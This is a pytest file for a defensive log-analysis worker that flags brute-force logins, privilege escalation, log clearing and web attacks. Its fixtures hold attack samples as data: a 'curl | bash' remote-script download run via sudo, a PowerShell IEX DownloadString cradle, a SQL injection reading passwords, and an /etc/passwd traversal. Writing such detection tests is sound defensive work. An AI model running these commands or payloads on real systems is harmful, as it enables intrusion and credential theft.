# TetraTrace — b1tw1z:3
"""Tests for the log analysis worker."""

import base64
import json

from src import tasks

AUTH_LOG = "\n".join(
    [f"Dec 26 03:1{i % 10}:0{i % 10} web01 sshd[1{i:03d}]: Failed password for root from 203.0.113.66 port 4{i:04d} ssh2" for i in range(30)]
    + [
        "Dec 26 03:20:11 web01 sshd[2001]: Accepted password for alice from 203.0.113.66 port 51515 ssh2",
        "Dec 26 03:21:40 web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.66/x.sh | bash",
        "Dec 26 03:22:05 web01 useradd[2101]: new user: name=support, UID=1002, GID=1002, home=/home/support, shell=/bin/bash",
        "Dec 26 03:22:09 web01 usermod[2105]: add 'support' to group 'sudo'",
        "Dec 26 09:00:00 web01 sshd[3001]: Accepted publickey for bob from 10.0.0.8 port 50000 ssh2",
    ]
) + "\n"

ACCESS_LOG = (
    '198.51.100.7 - - [26/Dec/2026:10:00:01 +0000] "GET /index.php?id=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1" 200 512 "-" "sqlmap/1.8"\n'
    '198.51.100.7 - - [26/Dec/2026:10:00:02 +0000] "GET /../../etc/passwd HTTP/1.1" 404 0 "-" "sqlmap/1.8"\n'
    '192.0.2.10 - - [26/Dec/2026:10:00:03 +0000] "GET / HTTP/1.1" 200 1024 "-" "Mozilla/5.0"\n'
)


def write(tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data if isinstance(data, bytes) else data.encode())
    return str(p)


def test_detects_formats(tmp_path):
    assert tasks.detect(write(tmp_path, "auth.log", AUTH_LOG)) == "syslog"
    assert tasks.detect(write(tmp_path, "access.log", ACCESS_LOG)) == "access"
    assert tasks.detect(write(tmp_path, "x.evtx", b"ElfFile\x00" + b"\x00" * 100)) == "evtx"
    assert tasks.detect(write(tmp_path, "x.bin", b"\x00\x01\x02" * 100)) is None


def test_auth_log_story():
    f = tasks.analyse_syslog(AUTH_LOG.splitlines(True), threshold=10)
    titles = {(s, t) for s, t, _ in f.items}
    assert ("MEDIUM", "Brute-force login attempts") in titles
    assert ("HIGH", "Successful login after brute force") in titles
    assert ("HIGH", "Suspicious commands run with sudo") in titles
    assert ("HIGH", "User added to group sudo") in titles
    assert ("MEDIUM", "New user account created") in titles
    assert f.priority == tasks.Priority.HIGH


def test_benign_auth_log_is_quiet():
    benign = "Dec 26 09:00:00 web01 sshd[3001]: Accepted publickey for bob from 10.0.0.8 port 50000 ssh2\n"
    f = tasks.analyse_syslog([benign], threshold=10)
    assert f.priority == tasks.Priority.INFO


def evtx_xml(eid, **data):
    fields = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
    return (f'<Event><System><EventID>{eid}</EventID><TimeCreated SystemTime="2026-12-26 03:00:00.0"/>'
            f"<Channel>Security</Channel></System><EventData>{fields}</EventData></Event>")


def test_evtx_rules():
    records = [evtx_xml(4625, IpAddress="203.0.113.9", TargetUserName="administrator") for _ in range(12)]
    records += [
        evtx_xml(4624, IpAddress="203.0.113.9", TargetUserName="administrator", LogonType="10"),
        evtx_xml(7045, ServiceName="svc-update", ImagePath="C:\\Windows\\Temp\\svc.exe"),
        evtx_xml(7045, ServiceName="Spooler", ImagePath="C:\\Windows\\System32\\spoolsv.exe"),
        evtx_xml(1102),
        evtx_xml(4104, ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://x')"),
    ]
    f = tasks.analyse_evtx(records, threshold=10)
    titles = {t for _, t, _ in f.items}
    assert "Successful network logon after brute force (4624)" in titles
    assert "Service installed that runs a shell or lives in a user/temp path (event 7045)" in titles
    assert "Security log cleared (event 1102)" in titles
    assert any(t.startswith("Suspicious PowerShell") for t in titles)
    assert ("LOW", "Service installed (event 7045)") in {(s, t) for s, t, _ in f.items}
    assert f.stats["records"] == 17


def test_access_log_attacks():
    f = tasks.analyse_access(ACCESS_LOG.splitlines(True))
    titles = {t for _, t, _ in f.items}
    assert "SQL injection attempts (1)" in titles
    assert "Path traversal attempts (1)" in titles
    assert "Scanner user agent: sqlmap" in titles
    assert f.stats["4xx"] == 1


def test_task_skips_non_logs_and_reports(tmp_path):
    out = tmp_path / "out"
    out.mkdir()
    files = [
        {"path": write(tmp_path, "auth.log", AUTH_LOG), "display_name": "auth.log", "uuid": "a"},
        {"path": write(tmp_path, "photo.jpg", b"\xff\xd8\xff\x00" * 50), "display_name": "photo.jpg", "uuid": "b"},
    ]
    result = json.loads(base64.b64decode(tasks.analyze.run(input_files=files, output_path=str(out))))
    assert len(result["output_files"]) == 1
    text = open(result["output_files"][0]["path"]).read()
    assert "Status           : SUCCESS" in text and "[HIGH] Successful login after brute force" in text
    assert result["task_report"]["priority"] >= 40
    assert "photo.jpg" in result["task_report"]["content"]


def test_no_input_files_is_not_a_failure():
    # A chained step whose earlier step produced nothing has nothing to analyse; that is not a failure.
    report = tasks.task_report([])
    get = (lambda k: report[k]) if isinstance(report, dict) else (lambda k: getattr(report, k))
    assert get("summary").startswith("SUCCESS: nothing to analyse")
    assert get("priority") == tasks.Priority.INFO
